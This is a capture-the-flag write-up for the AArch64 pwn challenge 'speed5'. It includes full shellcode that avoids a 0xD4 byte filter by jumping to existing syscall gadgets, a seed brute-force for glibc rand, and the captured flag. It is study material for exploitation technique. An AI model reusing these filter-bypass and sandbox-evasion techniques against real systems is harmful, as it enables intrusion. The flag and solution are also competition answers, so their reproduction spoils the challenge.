# speed5 — CTF Writeup

**Category:** pwn  
**Architecture:** AArch64 (ARM64 Little-Endian)  
**Challenge:** `nc speed5.play.ctf.se 9119`  
**Flag:** `midnight{00bcdacc0a20c497cca29411b876755d}`

---

## Overview

AArch64 binary running under a patched `qemu-aarch64`. It installs a `write_stdout` seccomp profile then executes user-supplied shellcode. The flag is hidden in an 8MB mmap using a glibc scatter algorithm seeded from `/dev/urandom`. We must:
1. Write shellcode that scans the mmap and exfiltrates non-zero bytes — without using the byte `0xD4`
2. Brute-force the 32-bit seed from the collected (offset, value) pairs to reconstruct flag character order

---

## Recon

```bash
file speed5
# ELF 64-bit LSB executable, ARM aarch64, statically linked
```

### Binary internals

**`load_flag` (0x400bf0):**
```c
int fd = open("/dev/urandom", O_RDONLY);
read(fd, &seed, 4);          // 32-bit random seed
srandom(seed);
void *mmap = mmap(NULL, 0x800000, PROT_READ|PROT_WRITE, MAP_ANON|MAP_PRIVATE, -1, 0);
for (int i = 0; i < flag_len; i++) {
    uint32_t pos = rand() & 0x7FFFFF;
    while (mmap[pos]) pos = rand() & 0x7FFFFF;  // skip collisions
    mmap[pos] = flag[i];
}
```

**`execute_shellcode` (0x400aec):**
```
mmap RWX region → memcpy shellcode → mprotect R+X → init_sandbox(0x1338) → blr x1
```
Shellcode receives `x0 = mmap_base` (the 8MB flag region).

### Sandbox: write_stdout profile (prctl 0x1338)

Allowed host syscalls:

| syscall | host # (x86_64) |
|---------|----------------|
| write(fd=1) | 1 |
| exit | 60 |
| rt_sigprocmask | 14 |
| rt_sigaction | 13 |

Default: `SECCOMP_RET_TRAP` → SIGSYS.

---

## Obstacle 1: 0xD4 Byte Filter

The binary checks every shellcode byte for `0xD4` and rejects the payload if found. In AArch64 LE, **all privileged instructions** have `0xD4` as their most-significant byte:

| Instruction | Encoding (LE) |
|-------------|---------------|
| `svc #0`    | `01 00 00 d4` |
| `hvc #0`    | `02 00 00 d4` |
| `brk #0`    | `00 00 20 d4` |

We cannot issue syscalls directly from shellcode.

### Fix: Library Gadgets via `blr`/`br`

The binary contains existing `svc` instructions in its text segment. We load their addresses into registers and jump there.

**`__write_nocancel` at 0x418780** — simple write wrapper, no pthread/futex:
```
418780: stp x29, x30, [sp, #-16]!
418784: sxtw x0, w0
418788: mov x8, #0x40           ; SYS_write
41878c: mov x29, sp
418790: svc #0x0                ; ← we reuse this
418794: ...
418798: ldp x29, x30, [sp], #16
41879c: ret
```

**Why not `__libc_write` (0x418370)?** It calls `__pthread_enable_asynccancel` → `futex` → SIGSYS (futex blocked by seccomp).

Load address and call — all encodings are 0xD4-free:
```asm
movz x9, #0x8780           // 09 f0 90 d2  ✓
movk x9, #0x0041, lsl #16  // 29 08 a0 f2  ✓
blr  x9                    // 20 01 3f d6  ✓
```

**Bare `svc #0` gadget at 0x400364** for exit:
```asm
movz x27, #0x0364
movk x27, #0x0040, lsl #16
mov  x0, #0
movz x8, #93               ; __NR_exit = 93
br   x27                   // jump to bare svc
```

---

## Obstacle 2: Recovering the Flag Order

The flag bytes are **scattered** into the mmap at random positions. We can read all 43 non-zero bytes (flag length = 43) but don't know what order they go in — that's determined by the `srandom` seed.

We must brute-force all 2^32 possible seeds (~4 billion).

---

## Shellcode: Scan & Exfiltrate

```asm
_start:
    mov x20, x0              // x20 = mmap_base (passed in x0)
    sub sp, sp, #1024
    mov x22, sp              // x22 = output buffer

    movz x19, #0
    movk x19, #0x0080, lsl #16   // x19 = 0x800000 (8MB)
    mov x21, #0              // index
    mov x23, #0              // output_len

    movz x9, #0x8780         // __write_nocancel
    movk x9, #0x0041, lsl #16
    movz x27, #0x0364        // bare svc gadget
    movk x27, #0x0040, lsl #16

scan_loop:
    cmp x21, x19
    b.ge write_output
    ldrb w0, [x20, x21]
    cbz w0, scan_next
    add x11, x22, x23
    str w21, [x11]           // u32 offset (LE)
    strb w0, [x11, #4]       // u8 value
    add x23, x23, #5
scan_next:
    add x21, x21, #1
    b scan_loop

write_output:
    mov x0, #1               // fd = stdout
    mov x1, x22              // buf
    mov x2, x23              // len
    blr x9                   // call __write_nocancel

    mov x0, #0
    movz x8, #93
    br x27                   // exit
```

Build and verify:
```bash
aarch64-linux-gnu-as sc.S -o sc.o
aarch64-linux-gnu-objcopy -O binary --only-section=.text sc.o sc.bin
python3 -c "
d=open('sc.bin','rb').read()
bad=[i for i,b in enumerate(d) if b==0xd4]
print('BAD:',bad or 'none')
print(len(d),'bytes')
"
# → BAD: none, 112 bytes
```

---

## Brute Force: Reconstruct Flag Order

### How glibc `rand` works (TYPE-3, 31-word state)

```c
// srand — LCG init + 310 warm-up steps
void my_srand(int32_t st[31], unsigned seed) {
    int64_t w = seed ? seed : 1;
    st[0] = w;
    for (int i = 1; i < 31; i++) {
        w = (16807LL * w) % 2147483647LL;
        st[i] = w;
    }
    // 10 × 31-step cycles = 310 warm-up iterations
    for (int c = 0; c < 10; c++)
        for (int i = 0; i < 31; i++) st[(i+3)%31] += st[i];
}

// rand — advance one step
#define RAND_ONE(st, fi, ri, out) do { \
    (st)[fi] += (st)[ri];              \
    (out) = (uint32_t)(st)[fi] >> 1;  \
    if (++(fi) == 31) (fi) = 0;       \
    if (++(ri) == 31) (ri) = 0;       \
} while(0)
// Initial state: fi=SEP=3, ri=0
```

### Strategy

1. **Pre-filter** — for a candidate seed, check the first `rand() & 0x7FFFFF` hits one of our 43 observed offsets. Probability ≈ 43/8M → rejects 99.9995% of seeds instantly.
2. **Full verify** — simulate the scatter, confirm all 43 observed offsets appear.
3. **Reconstruct** — replay the simulation, map each generated position to its byte value in generation order.

### Performance

- 2 threads × ~2.78M seeds/sec = ~5.56M seeds/sec
- Full 2^32 sweep: ~770 seconds (~13 min)
- In practice, found at ~9% (~1.1 min)

---

## Exploit Flow

```bash
# 1. Run exploit — sends shellcode, saves (offset,byte) pairs
python3 exploit.py
# → Saved 215 bytes (43 pairs) to /tmp/speed5_output.bin

# 2. Brute force
gcc -O3 -o brute2 brute2.c -lpthread
./brute2 /tmp/speed5_output.bin
# → SEED: 0x0de9f30c
# → FLAG: midnight{00bcdacc0a20c497cca29411b876755d}
```

---

## Flag

```
midnight{00bcdacc0a20c497cca29411b876755d}
```

---

## Summary

| Step | Detail |
|------|--------|
| Target arch | AArch64 LE |
| Sandbox | qemu prctl(0x1338) → write_stdout seccomp |
| Byte filter | 0xD4 blocks all AArch64 `svc`/`brk`/`hvc` |
| Fix | Jump to `__write_nocancel` (0x418780) via `blr` |
| Flag hiding | glibc `srandom` scatter into 8MB mmap |
| Recovery | Brute-force 2^32 seeds, inline glibc rand, 2 threads |
| Time | ~1.1 min (found at 9% of search space) |
